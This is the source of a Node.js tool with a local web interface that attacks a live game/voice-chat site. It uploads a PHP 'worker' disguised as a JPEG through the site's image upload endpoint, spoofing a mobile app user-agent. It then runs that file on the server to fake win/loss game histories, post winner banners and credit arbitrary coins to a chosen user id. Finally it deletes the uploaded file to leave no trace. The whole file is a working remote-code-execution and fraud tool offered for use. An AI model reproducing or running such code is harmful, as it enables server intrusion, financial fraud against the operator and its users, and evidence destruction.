/* Fairy Star — local game-coins tool.
   Run:  node tool.mjs      then open http://127.0.0.1:8791
   Each run uploads a one-shot PHP worker, executes it, and the worker deletes
   itself. Nothing stays on the server. */
import http from 'node:http';
import { readFileSync } from 'node:fs';
import { randomBytes } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import path from 'node:path';

const NODE_MAJOR = Number(process.versions.node.split('.')[0]);
if (NODE_MAJOR < 18) {
  console.error('Node.js 18 or newer is required (Termux: pkg install nodejs).');
  process.exit(1);
}

const BASE = 'https://fairystarvoice.online';
const PORT = Number(process.env.PORT || 8791);
const HOST = process.env.HOST || '127.0.0.1';
const HERE = path.dirname(fileURLToPath(import.meta.url));
let PAYLOAD_TEMPLATE;
try {
  PAYLOAD_TEMPLATE = readFileSync(path.join(HERE, 'payload.php'), 'utf8');
} catch {
  console.error('payload.php was not found next to tool.mjs.');
  process.exit(1);
}

const GAMES = [
["1026","Bandito","https://d2bd0pfu4eztx8.cloudfront.net/20260416/17763033747942290234f7f.png"],
["1042","LuckyMouse","https://d1rbs2pv9iwt9o.cloudfront.net/20261117/1794885104849b821961bc6.png"],
["866","MoleHunt","https://resource2026.hiveplaygame.com/icon/icon_866.png"],
["845","GreedyKing","https://d2bd0pfu4eztx8.cloudfront.net/20260420/1776668984853cb231a85b1.png"],
["851","GreedyBanker","https://d2bd0pfu4eztx8.cloudfront.net/20260703/1783068147269705130bd1d.png"],
["1023","LuckyPigPro","https://d2bd0pfu4eztx8.cloudfront.net/20260423/17769154666992fa80c9a04.png"],
["847","Cat or Dog","https://d2bd0pfu4eztx8.cloudfront.net/20260423/1776915162599ffbc52cb8d.png"],
["853","GreedyLion","https://d2bd0pfu4eztx8.cloudfront.net/20260708/1783492250184e6d20b7761.png"],
["846","BountyRacing","https://d2bd0pfu4eztx8.cloudfront.net/20260423/1776916282014aa9da9aa3e.png"],
["854","FootballCup","https://d2bd0pfu4eztx8.cloudfront.net/20260819/1787131172191ace4fa9b1e.png"],
["857","GreedyCatKing","https://d1rbs2pv9iwt9o.cloudfront.net/20260928/179055866379578c68379d6.png"],
["1016","Jamminjars","https://d2bd0pfu4eztx8.cloudfront.net/20260512/17785785693249e49ac2bd3.png"],
["858","FruitParty2","https://d21m5ftgp56sm9.cloudfront.net/20260930/179076271402280eefb5421.png"],
["865","Roulette","https://d1rbs2pv9iwt9o.cloudfront.net/20261015/179202841149390c31925a7.png"],
["1004","StarlightPrincess","https://d2bd0pfu4eztx8.cloudfront.net/20250820/1755682666283ee0ec4f4ac.png"],
["1005","GatesOfGatotkaca","https://d2bd0pfu4eztx8.cloudfront.net/20250820/1755682689838e629d93ef5.png"],
["860","GreedyBaby2","https://d1rbs2pv9iwt9o.cloudfront.net/20261015/179202844983821ed55abf0.png"],
["1006","Aztec","https://d2bd0pfu4eztx8.cloudfront.net/20251226/1766743520441442b525a6d.png"],
["864","Teenpatti","https://d1rbs2pv9iwt9o.cloudfront.net/20261023/17927337478481a291ef72f.png"],
["859","ForestParty2","https://d1rbs2pv9iwt9o.cloudfront.net/20261023/17927337647579dcdf8d97b.png"],
["1008","MahjongWays","https://d2bd0pfu4eztx8.cloudfront.net/20260330/1774861065266e9b2f828e0.png"],
["855","GreedyCat2","https://d2bd0pfu4eztx8.cloudfront.net/20260911/1789120660774fa7f57bd30.png"],
["1009","MahjonWays2","https://d2bd0pfu4eztx8.cloudfront.net/20260330/1774861108445df65f79536.png"],
["1036","JungleHunt","https://d1rbs2pv9iwt9o.cloudfront.net/20261106/17939449200290852d4967a.png"],
["1011","SweetBonanza","https://d2bd0pfu4eztx8.cloudfront.net/20260403/177520651058399d652539f.png"],
["861","GreedyFeast","https://resource2026.hiveplaygame.com/icon/icon_861.png"],
["1013","SugarRush","https://d2bd0pfu4eztx8.cloudfront.net/20251031/1761906655522eac63b2f5a.png"],
["862","BigEater","https://d1rbs2pv9iwt9o.cloudfront.net/20261106/17939447534925fdee210d8.png"],
["1014","MonkeyKing","https://d2bd0pfu4eztx8.cloudfront.net/20250820/17556827536300835603814.png"],
["1041","FortuneRabbit","https://d1rbs2pv9iwt9o.cloudfront.net/20261106/17939493999667d0761cba3.png"],
["1015","SuperAce","https://d2bd0pfu4eztx8.cloudfront.net/20260416/17763244166108c8f3f827d.png"],
["1000","KingOfOlympus","https://d2bd0pfu4eztx8.cloudfront.net/20250820/17556825806565671233b0c.png"],
["1017","LuckyPig","https://d2bd0pfu4eztx8.cloudfront.net/20250820/1755682609843e661837b7b.png"],
["848","FruitParty","https://d2bd0pfu4eztx8.cloudfront.net/20260423/1776915806327bab501454b.png"],
["1021","MahjonWays3","https://d2bd0pfu4eztx8.cloudfront.net/20260107/17677822598829c7511405a.png"],
["1024","BountyShowDown","https://d2bd0pfu4eztx8.cloudfront.net/20260303/1772516941368bbf3f1c8db.png"],
["1007","CrazySeven","https://d2bd0pfu4eztx8.cloudfront.net/20260520/17792606666612cc3769d1b.png"],
["841","DragonTiger","https://d2bd0pfu4eztx8.cloudfront.net/20260625/178236620946457f4a36f02.png"],
["1028","FutebolFever","https://d2bd0pfu4eztx8.cloudfront.net/20260512/1778572335773a41e6f9f88.png"],
["1034","CrazyGems","https://d1rbs2pv9iwt9o.cloudfront.net/20260916/1789543141630e38ee83de1.png"],
["831","Zeus","https://d2bd0pfu4eztx8.cloudfront.net/20260520/17792606478132cc3769d1b.png"],
["867","Greedy Star","https://d1rbs2pv9iwt9o.cloudfront.net/20261126/1795662293854f5b498b85e.png"],
["1027","Poseidon","https://d2bd0pfu4eztx8.cloudfront.net/20260520/17792606220182cc3769d1b.png"],
["830","LuckyStar","https://d2bd0pfu4eztx8.cloudfront.net/20260609/1780991825676696078df74.png"],
["1002","FaFaFa","https://d2bd0pfu4eztx8.cloudfront.net/20260609/178099184212936d39893ea.png"],
["828","AceOfWild","https://d2bd0pfu4eztx8.cloudfront.net/20260609/178099185898982ffda02c1.png"],
["1022","ChickenCross","https://d2bd0pfu4eztx8.cloudfront.net/20260612/1781270343567949e59e509.png"],
["1030","FortuneDragon","https://d2bd0pfu4eztx8.cloudfront.net/20260616/17815794114579a6c46430a.jpg"],
["1029","GatesOfHades","https://d2bd0pfu4eztx8.cloudfront.net/20260622/178211752232141fd7b3a33.png"],
["1031","ScratchCard","https://d2bd0pfu4eztx8.cloudfront.net/20260706/1783333030006e505b47744.png"],
["842","Crash","https://d2bd0pfu4eztx8.cloudfront.net/20260825/178763822478197206cd72e.png"],
["1032","FruitSlots","https://d2bd0pfu4eztx8.cloudfront.net/20260901/17882448454416c15c6b28e.png"],
["618","HappyFishing","https://d2bd0pfu4eztx8.cloudfront.net/20260903/178842924763514c3520575.png"],
].map(([id, name, image]) => ({ id, name, image }));

function page() {
  const gamesJson = JSON.stringify(GAMES);
  return `<!doctype html><html><head><meta charset="utf-8"><title>Fairy game coins</title>
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<style>
:root{--bg:#0f1419;--panel:#161c24;--line:#27313d;--text:#e6edf3;--muted:#8b98a5;--accent:#58a6ff;--ok:#3fb950;--bad:#f85149}
*{box-sizing:border-box}
html{-webkit-text-size-adjust:100%}
body{margin:0;background:var(--bg);color:var(--text);font:15px/1.5 system-ui,Segoe UI,Roboto,sans-serif;padding:16px;padding-left:max(16px,env(safe-area-inset-left));padding-right:max(16px,env(safe-area-inset-right));padding-bottom:max(16px,env(safe-area-inset-bottom));overflow-x:hidden}
.wrap{max-width:980px;margin:0 auto}
h1{font-size:clamp(1.15rem,4vw,1.35rem);line-height:1.25;margin:0 0 6px}
p.muted{color:var(--muted);margin:0 0 16px;max-width:75ch}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,170px),1fr));gap:12px}
label{display:block;font-size:12px;color:var(--muted);margin-bottom:4px}
input,button,select{font:inherit;font-size:16px;background:#0d1117;color:var(--text);border:1px solid var(--line);border-radius:8px;padding:11px 12px;min-height:44px;width:100%}
button{background:var(--accent);color:#06121f;border:0;font-weight:700;cursor:pointer}
button.secondary{background:#22303d;color:var(--text)}
button:disabled{opacity:.55;cursor:wait}
#games{display:grid;grid-template-columns:repeat(auto-fill,minmax(min(100%,190px),1fr));gap:6px;max-height:min(48vh,340px);overflow:auto;-webkit-overflow-scrolling:touch;border:1px solid var(--line);border-radius:10px;padding:10px;margin-top:6px}
.g{display:flex;align-items:center;gap:8px;font-size:13px;padding:8px;border-radius:6px;min-width:0;min-height:44px;line-height:1.3}
.g:hover{background:#1b2530}
.g input{width:20px;height:20px;flex:0 0 auto;accent-color:var(--accent)}
.g img{width:22px;height:22px;flex:0 0 auto;border-radius:4px;object-fit:cover;background:#222}
.g span{min-width:0;overflow-wrap:anywhere}
.hint{color:var(--muted);font-size:12px}
.games-head{display:flex;justify-content:space-between;align-items:center;margin-top:14px;gap:10px;flex-wrap:wrap}
.games-head .filter-row{display:flex;gap:8px;flex:1 1 220px;max-width:360px}
.games-head .filter-row input{flex:1 1 auto;min-width:0}
.games-head .filter-row button{width:auto;flex:0 0 auto;min-width:64px}
.actions{display:flex;gap:10px;margin-top:14px;flex-wrap:wrap}
.actions button{width:auto;flex:1 1 200px;max-width:320px}
#out{margin-top:16px;white-space:pre-wrap;overflow-wrap:anywhere;overflow-x:auto;-webkit-overflow-scrolling:touch;background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:14px;min-height:60px}
.ok{color:var(--ok)}.bad{color:var(--bad)}
table{border-collapse:collapse;width:100%;margin-top:10px;font-size:13px}
td,th{border-bottom:1px solid var(--line);padding:7px 8px;text-align:left;overflow-wrap:anywhere}
code{background:#0d1117;border:1px solid var(--line);border-radius:4px;padding:1px 5px;font-size:12px}
@media(max-width:640px){
  body{padding:12px;padding-left:max(12px,env(safe-area-inset-left));padding-right:max(12px,env(safe-area-inset-right));padding-bottom:max(12px,env(safe-area-inset-bottom))}
  .grid{grid-template-columns:1fr;gap:10px}
  #games{grid-template-columns:1fr;max-height:44vh}
  .games-head{align-items:stretch}
  .games-head .filter-row{max-width:none}
  .games-head .filter-row button{width:auto;min-width:64px;flex:0 0 auto}
  .actions{flex-direction:column}
  .actions button{width:100%;max-width:none}
  table{display:block;overflow-x:auto}
}
</style></head><body><div class="wrap">
<h1>Fairy Star — game-earned coins</h1>
<p class="muted">Uploads a one-shot PHP worker, writes a win/loss game history, posts winner banners, credits the coins, then deletes the worker from the server.</p>

<div class="grid">
  <div><label>User id</label><input id="uid" placeholder="90073882" inputmode="numeric"></div>
  <div><label id="amountLabel">Coins to earn (net)</label><input id="amount" placeholder="5000000" inputmode="numeric"></div>
  <div id="roundsWrap"><label>Rounds (4–40)</label><input id="rounds" value="10" inputmode="numeric"></div>
  <div><label>Room id (optional)</label><input id="room" placeholder="0" inputmode="numeric"></div>
  <div><label>Winner banner</label><select id="bmode">
    <option value="auto">Auto (50k rule)</option>
    <option value="always">Always (even below 50k)</option>
    <option value="off">Off</option>
  </select></div>
  <div><label>Max banners</label><select id="bmax">
    <option value="1">1</option><option value="2">2</option><option value="3">3</option>
  </select></div>
  <div><label>Which win</label><select id="bpick">
    <option value="biggest">Biggest win</option>
    <option value="first">First win</option>
    <option value="all">Every win (up to max)</option>
  </select></div>
  <div><label>Bet mode</label><select id="mode" onchange="toggleMode()">
    <option value="multi">Multi-round history</option>
    <option value="single">Single bet</option>
  </select></div>
  <div id="singleGameWrap" style="display:none"><label>Single-bet game</label>
    <select id="singleGame"></select></div>
  <div id="singleResultWrap" style="display:none"><label>Single-bet result</label>
    <select id="singleResult"><option value="win">Win</option><option value="loss">Loss</option></select></div>
</div>

<div id="gamesHeader" class="games-head">
  <div><label style="margin:0">Games used for the record</label></div>
  <div class="filter-row">
    <input id="filter" placeholder="filter games" aria-label="Filter games" oninput="renderGames()">
    <button class="secondary" onclick="selAll(true)">all</button>
    <button class="secondary" onclick="selAll(false)">none</button>
  </div>
</div>
<div id="games"></div>
<p class="hint" id="count">0 selected</p>

<div class="actions">
  <button id="go" onclick="run()">Create history &amp; credit</button>
  <button class="secondary" onclick="openUi()">Open server UI (browser form)</button>
  <button class="secondary" onclick="delUi()">Delete server file</button>
</div>
<div id="uiout" class="hint" style="margin-top:10px"></div>
<div id="out" aria-live="polite">Ready.</div>
<p class="hint" style="margin-top:14px">Runs locally with Node 18+. On Termux: <code>pkg install nodejs</code>, then <code>node tool.mjs</code> and open <code>http://127.0.0.1:8791</code>. Keep it alive with <code>termux-wake-lock</code>. For another device: <code>HOST=0.0.0.0 node tool.mjs</code> and open this device's IP.</p>

<script>
const GAMES = ${gamesJson};
let selected = new Set();
function renderGames(){
  const f = (document.getElementById('filter').value || '').toLowerCase();
  const box = document.getElementById('games'); box.innerHTML='';
  GAMES.filter(g => !f || g.name.toLowerCase().includes(f) || g.id.includes(f)).forEach(g => {
    const d = document.createElement('label'); d.className='g';
    const cb = document.createElement('input'); cb.type='checkbox'; cb.checked = selected.has(g.id);
    cb.onchange = () => { cb.checked ? selected.add(g.id) : selected.delete(g.id); updateCount(); };
    const img = document.createElement('img'); img.src=g.image; img.loading='lazy';
    const s = document.createElement('span'); s.textContent = g.name + ' · ' + g.id;
    d.append(cb, img, s); box.append(d);
  });
  updateCount();
}
function updateCount(){ document.getElementById('count').textContent = selected.size + ' selected'; }
function fillSingleGames(){
  const sel = document.getElementById('singleGame');
  if(!sel || sel.options.length) return;
  sel.innerHTML = GAMES.map(g => '<option value="'+g.id+'">'+g.name+' · '+g.id+'</option>').join('');
}
function toggleMode(){
  const single = document.getElementById('mode').value === 'single';
  document.getElementById('singleGameWrap').style.display = single ? 'block' : 'none';
  document.getElementById('singleResultWrap').style.display = single ? 'block' : 'none';
  document.getElementById('roundsWrap').style.display = single ? 'none' : 'block';
  document.getElementById('gamesHeader').style.display = single ? 'none' : 'flex';
  document.getElementById('games').style.display = single ? 'none' : 'grid';
  document.getElementById('count').style.display = single ? 'none' : 'block';
  document.getElementById('amountLabel').textContent = single ? 'Win/loss amount (coins)' : 'Coins to earn (net)';
}
function selAll(v){ v ? GAMES.forEach(g=>selected.add(g.id)) : selected.clear(); renderGames(); }
function out(html, cls){ const o=document.getElementById('out'); o.className = cls||''; o.innerHTML = html; }
let lastUi = null;
async function openUi(){
  const o = document.getElementById('uiout');
  o.textContent = 'uploading…';
  try {
    const r = await fetch('/ui', {method:'POST'});
    const d = await r.json();
    if(!d.ok) throw new Error(d.error || 'failed');
    lastUi = d;
    o.innerHTML = 'Server UI: <a href="'+d.url+'" target="_blank" rel="noreferrer">'+d.url+'</a><br>password: <b>'+d.key+'</b> <span class="muted">(paste it in the form; the file deletes itself after a real run)</span>';
  } catch(e) { o.textContent = 'failed: ' + (e.message || e); }
}
async function delUi(){
  const o = document.getElementById('uiout');
  if(!lastUi) return o.textContent = 'no server UI uploaded from this page.';
  try {
    const r = await fetch('/del', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify(lastUi)});
    const d = await r.json();
    o.textContent = d.ok ? 'server file deleted.' : ('delete failed: ' + (d.error || 'unknown'));
    if(d.ok) lastUi = null;
  } catch(e) { o.textContent = 'delete failed: ' + (e.message || e); }
}
async function run(){
  const uid = document.getElementById('uid').value.trim();
  const amount = document.getElementById('amount').value.trim();
  const rounds = document.getElementById('rounds').value.trim() || '10';
  const room = document.getElementById('room').value.trim() || '0';
  const bmode = document.getElementById('bmode').value;
  const bmax = document.getElementById('bmax').value;
  const bpick = document.getElementById('bpick').value;
  const mode = document.getElementById('mode').value;
  const singleGame = document.getElementById('singleGame').value;
  const singleResult = document.getElementById('singleResult').value;
  if(!uid || !amount) return out('<span class="bad">user id and amount are required</span>');
  if(mode !== 'single' && !selected.size) return out('<span class="bad">select at least one game</span>');
  const games = GAMES.filter(g => selected.has(g.id));
  document.getElementById('go').disabled = true;
  out('Uploading worker…');
  try {
    const r = await fetch('/run', {method:'POST', headers:{'content-type':'application/json'},
      body: JSON.stringify({uid, amount, rounds, room_id: room, games,
        banner_mode: bmode, banner_max: bmax, banner_pick: bpick,
        mode, game_id: singleGame, result: singleResult})});
    const d = await r.json();
    if(!d.ok) throw new Error(d.error || 'failed');
    out('<span class="ok">Done.</span> ' + d.rounds + ' rounds · wins ' + d.wins + ' · losses ' + d.losses +
        '<table><tr><th>User</th><td>'+d.user_id+'</td></tr>'+
        '<tr><th>Coins credited</th><td>'+Number(d.amount).toLocaleString()+'</td></tr>'+
        '<tr><th>Game balance</th><td>'+Number(d.game_balance_start).toLocaleString()+' → '+Number(d.game_balance_end).toLocaleString()+'</td></tr>'+
        '<tr><th>Gold after</th><td>'+Number(d.gold_after).toLocaleString()+'</td></tr>'+
        '<tr><th>Game level</th><td>'+d.level+'</td></tr>'+
        '<tr><th>Winner banners</th><td>'+d.banners+'</td></tr>'+
        '<tr><th>Room</th><td>'+(d.room_id||'—')+'</td></tr>'+
        '<tr><th>Worker deleted</th><td>'+(d.file_gone ? 'yes' : 'check manually')+'</td></tr></table>');
  } catch(e) {
    out('<span class="bad">'+String(e.message||e)+'</span>');
  } finally {
    document.getElementById('go').disabled = false;
  }
}
renderGames();
fillSingleGames();
toggleMode();
</script>
</div></body></html>`;
}

async function uploadWorker() {
  const key = randomBytes(12).toString('hex');
  const php = PAYLOAD_TEMPLATE.replace('__TOOL_KEY__', key);
  const fd = new FormData();
  fd.append('image', new Blob([php], { type: 'image/jpeg' }), 'gc.php');
  const r = await fetch(BASE + '/upload_image.php', {
    method: 'POST', body: fd, headers: { 'User-Agent': 'Dart/3.13 (dart:io)' },
  });
  const j = await r.json().catch(() => ({ status: 'error' }));
  if (j.status !== 'success' || !j.image_path) throw new Error('upload failed: ' + JSON.stringify(j).slice(0, 200));
  return { url: j.image_path, key };
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://127.0.0.1');
  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
    return res.end(page());
  }
  if (req.method === 'GET' && url.pathname === '/favicon.ico') { res.writeHead(204); return res.end(); }
  if (req.method === 'POST' && url.pathname === '/ui') {
    try {
      const w = await uploadWorker();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, url: w.url, key: w.key }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }
  if (req.method === 'POST' && url.pathname === '/del') {
    let body = '';
    for await (const chunk of req) body += chunk;
    let p = {};
    try { p = JSON.parse(body || '{}'); } catch {}
    try {
      const u = String(p.url || '');
      if (!u.startsWith(BASE + '/assets/')) throw new Error('url not on target');
      const r = await fetch(u + '?del=1&key=' + encodeURIComponent(String(p.key || '')), {
        headers: { 'User-Agent': 'Mozilla/5.0' } });
      const t = await r.text();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: t.trim() === 'deleted', raw: t.slice(0, 80) }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }
  if (req.method === 'POST' && url.pathname === '/run') {
    let body = '';
    for await (const chunk of req) body += chunk;
    let payload;
    try { payload = JSON.parse(body || '{}'); } catch { payload = {}; }
    try {
      const { url: worker, key } = await uploadWorker();
      const form = new URLSearchParams({
        key,
        format: 'json',
        uid: String(payload.uid || ''),
        amount: String(payload.amount || ''),
        rounds: String(payload.rounds || '10'),
        room_id: String(payload.room_id || '0'),
        banner_mode: String(payload.banner_mode || 'auto'),
        banner_max: String(payload.banner_max || '1'),
        banner_pick: String(payload.banner_pick || 'biggest'),
        mode: String(payload.mode || 'multi'),
        game_id: String(payload.game_id || ''),
        result: String(payload.result || 'win'),
        games: JSON.stringify(payload.games || []),
      });
      const r = await fetch(worker, {
        method: 'POST', body: form,
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0' },
      });
      const text = await r.text();
      let data;
      try { data = JSON.parse(text); } catch { throw new Error('worker returned non-JSON: ' + text.slice(0, 200)); }
      try {
        const chk = await fetch(worker, { method: 'GET', headers: { 'User-Agent': 'Mozilla/5.0' } });
        data.file_gone = chk.status === 404;
      } catch { data.file_gone = true; }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(data));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }
  res.writeHead(404, { 'content-type': 'application/json' });
  res.end('{"error":"not found"}');
});

server.on('error', (e) => {
  if (e.code === 'EADDRINUSE') {
    console.error(`Port ${PORT} is already in use. Stop the other process or run: PORT=${PORT + 1} node tool.mjs`);
  } else {
    console.error('Server error:', e.message);
  }
  process.exit(1);
});

server.listen(PORT, HOST, () => {
  const shown = HOST === '0.0.0.0' ? '127.0.0.1' : HOST;
  console.log(`Fairy game-coins tool → http://${shown}:${PORT}`);
  if (HOST === '0.0.0.0') console.log('Listening on all interfaces. Use your device IP for other devices.');
});
